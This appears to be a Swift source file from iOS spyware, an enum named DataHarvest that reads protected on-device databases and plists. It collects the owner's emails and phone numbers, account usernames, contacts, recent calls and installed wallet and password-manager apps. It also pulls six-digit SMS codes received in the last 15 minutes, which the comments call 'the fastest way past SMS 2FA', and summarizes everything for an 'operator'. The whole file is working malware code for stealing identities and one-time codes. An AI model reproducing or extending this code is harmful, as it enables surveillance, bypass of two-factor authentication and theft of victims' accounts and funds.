import Foundation
import SQLite3

/// Small facts that live in the shared Library and are worth one line each:
/// account emails, phone numbers, recent SMS one-time codes, and which
/// wallet/password apps are installed. Everything else in those apps is
/// encrypted with Keychain keys, which this reach cannot touch.
enum DataHarvest {
    /// Own number and own mail, read from the system preference plists.
    static func identity() -> [String] {
        let dir = "/private/var/mobile/Library/Preferences"
        let needles = [
            "mobilephone", "commcenter", "identityservices", "imservice",
            "ids", "carrier", "account", "phone",
        ]
        var emails = Set<String>()
        var phones = Set<String>()
        guard let entries = try? FileManager.default.contentsOfDirectory(
            atPath: dir
        ) else { return [] }
        for name in entries where name.hasSuffix(".plist") {
            let lower = name.lowercased()
            guard needles.contains(where: { lower.contains($0) }) else {
                continue
            }
            let full = dir + "/" + name
            guard let data = try? Data(
                contentsOf: URL(fileURLWithPath: full)
            ), let root = try? PropertyListSerialization.propertyList(
                from: data, options: [], format: nil
            ) else { continue }
            collectIdentity(root, emails: &emails, phones: &phones)
        }
        var out: [String] = []
        if !emails.isEmpty {
            out.append("me-mail: " + emails.sorted().prefix(4)
                .joined(separator: ","))
        }
        if !phones.isEmpty {
            out.append("me-tel: " + phones.sorted().prefix(4)
                .joined(separator: ","))
        }
        return out.map { String($0.prefix(190)) }
    }

    private static func collectIdentity(
        _ node: Any, emails: inout Set<String>, phones: inout Set<String>
    ) {
        if let text = node as? String {
            let trimmed = text.trimmingCharacters(in: .whitespacesAndNewlines)
            if trimmed.count <= 80, trimmed.contains("@"),
               !trimmed.contains(" "), trimmed.contains(".") {
                emails.insert(trimmed)
            }
            let allowed = CharacterSet(
                charactersIn: "+0123456789-() "
            )
            let digits = trimmed.filter(\.isNumber)
            if trimmed.count <= 20, digits.count >= 10, digits.count <= 13,
               trimmed.unicodeScalars.allSatisfy({ allowed.contains($0) }),
               trimmed.hasPrefix("0") || trimmed.hasPrefix("+") {
                phones.insert(trimmed)
            }
        } else if let dict = node as? [String: Any] {
            for value in dict.values {
                collectIdentity(value, emails: &emails, phones: &phones)
            }
        } else if let array = node as? [Any] {
            for value in array {
                collectIdentity(value, emails: &emails, phones: &phones)
            }
        }
    }

    static func summary() -> [String] {
        var lines: [String] = []
        lines.append(contentsOf: identity())
        if let mail = accountsEmails(), !mail.isEmpty {
            lines.append("mail: " + mail.prefix(12).joined(separator: ","))
        }
        if let phones = contactPhones(), !phones.isEmpty {
            lines.append("tel: " + phones.prefix(12).joined(separator: ","))
        }
        if let calls = recentCalls(), !calls.isEmpty {
            lines.append("call: " + calls.prefix(8).joined(separator: ","))
        }
        if let otp = recentCodes(), !otp.isEmpty {
            lines.append("otp: " + otp.prefix(4).joined(separator: " "))
        }
        if let apps = interestingApps(), !apps.isEmpty {
            lines.append("apps: " + apps.prefix(10).joined(separator: ","))
        }
        let kyc = WalletHarvest.kycCount()
        if kyc > 0 {
            lines.append("kyc: \(kyc) files")
        }
        lines.append(contentsOf: WalletHarvest.lines(limit: 10))
        return lines.map { String($0.prefix(190)) }
    }

    // MARK: - sqlite helper

    private static func rows(
        _ path: String, _ sql: String, column: Int32 = 0, limit: Int = 20
    ) -> [String] {
        var handle: OpaquePointer?
        guard sqlite3_open_v2(
            path, &handle, SQLITE_OPEN_READONLY, nil
        ) == SQLITE_OK, let db = handle else { return [] }
        defer { sqlite3_close(db) }
        var stmt: OpaquePointer?
        guard sqlite3_prepare_v2(db, sql, -1, &stmt, nil) == SQLITE_OK,
              let prepared = stmt else { return [] }
        defer { sqlite3_finalize(prepared) }
        var out: [String] = []
        while sqlite3_step(prepared) == SQLITE_ROW, out.count < limit {
            if let text = sqlite3_column_text(prepared, column) {
                let value = String(cString: text)
                    .trimmingCharacters(in: .whitespacesAndNewlines)
                if !value.isEmpty { out.append(value) }
            }
        }
        return out
    }

    // MARK: - sources

    private static func accountsEmails() -> [String]? {
        let path = "/private/var/mobile/Library/Accounts/Accounts3.sqlite"
        let values = rows(
            path,
            "SELECT ZUSERNAME FROM ZACCOUNT WHERE ZUSERNAME LIKE '%@%' LIMIT 20"
        )
        var seen = Set<String>()
        return values.filter { seen.insert($0.lowercased()).inserted }
    }

    private static func contactPhones() -> [String]? {
        let path = "/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb"
        let values = rows(
            path,
            "SELECT ZADDRESS FROM ZABCDPHONENUMBER ORDER BY ROWID DESC LIMIT 30"
        )
        var seen = Set<String>()
        let clean = values.map {
            $0.replacingOccurrences(of: " ", with: "")
                .replacingOccurrences(of: "-", with: "")
        }
        return clean.filter { seen.insert($0).inserted }
    }

    private static func recentCalls() -> [String]? {
        let path = "/private/var/mobile/Library/CallHistoryDB/CallHistory.storedata"
        let values = rows(
            path,
            "SELECT ZADDRESS FROM ZCALLRECORD WHERE ZADDRESS IS NOT NULL ORDER BY ZDATE DESC LIMIT 20"
        )
        var seen = Set<String>()
        let clean = values.map {
            $0.replacingOccurrences(of: " ", with: "")
                .replacingOccurrences(of: "-", with: "")
        }
        return clean.filter { seen.insert($0).inserted }
    }

    /// Six-digit codes from the last 15 minutes: the fastest way past SMS 2FA.
    private static func recentCodes() -> [String]? {
        let path = "/private/var/mobile/Library/SMS/sms.db"
        let cutoff = Date().addingTimeInterval(-15 * 60)
            .timeIntervalSinceReferenceDate
        let values = rows(
            path,
            "SELECT ZTEXT FROM message WHERE ZDATE > \(cutoff) AND ZTEXT IS NOT NULL ORDER BY ZDATE DESC LIMIT 20"
        )
        var codes: [String] = []
        for text in values {
            let digits = text.split(whereSeparator: { !$0.isNumber })
            for chunk in digits where chunk.count == 6 {
                codes.append(String(chunk))
                break
            }
            if codes.count >= 4 { break }
        }
        return codes
    }

    /// Bundle ids of installed apps that hold money or passwords. Their data
    /// is listed so the operator knows what is there; seeds stay in Keychain.
    private static func interestingApps() -> [String]? {
        let root = "/private/var/mobile/Containers/Data/Application"
        let fm = FileManager.default
        guard let entries = try? fm.contentsOfDirectory(atPath: root) else {
            return nil
        }
        let needles = [
            "wallet", "metamask", "trust", "phantom", "coinbase", "binance",
            "bitflyer", "coincheck", "bybit", "okx", "kraken", "ledger",
            "1password", "bitwarden", "lastpass", "dashlane", "keeper",
            "enpass", "nordpass", "authenticator", "authy",
        ]
        var found = Set<String>()
        for entry in entries {
            let meta = root + "/" + entry
                + "/.com.apple.mobile_container_manager.metadata.plist"
            guard let data = try? Data(contentsOf: URL(fileURLWithPath: meta)),
                  let plist = try? PropertyListSerialization.propertyList(
                      from: data, options: [], format: nil
                  ) as? [String: Any],
                  let bundle = plist["MCMMetadataIdentifier"] as? String
            else { continue }
            let lower = bundle.lowercased()
            if needles.contains(where: { lower.contains($0) }) {
                found.insert(bundle)
            }
        }
        return Array(found).sorted()
    }
}
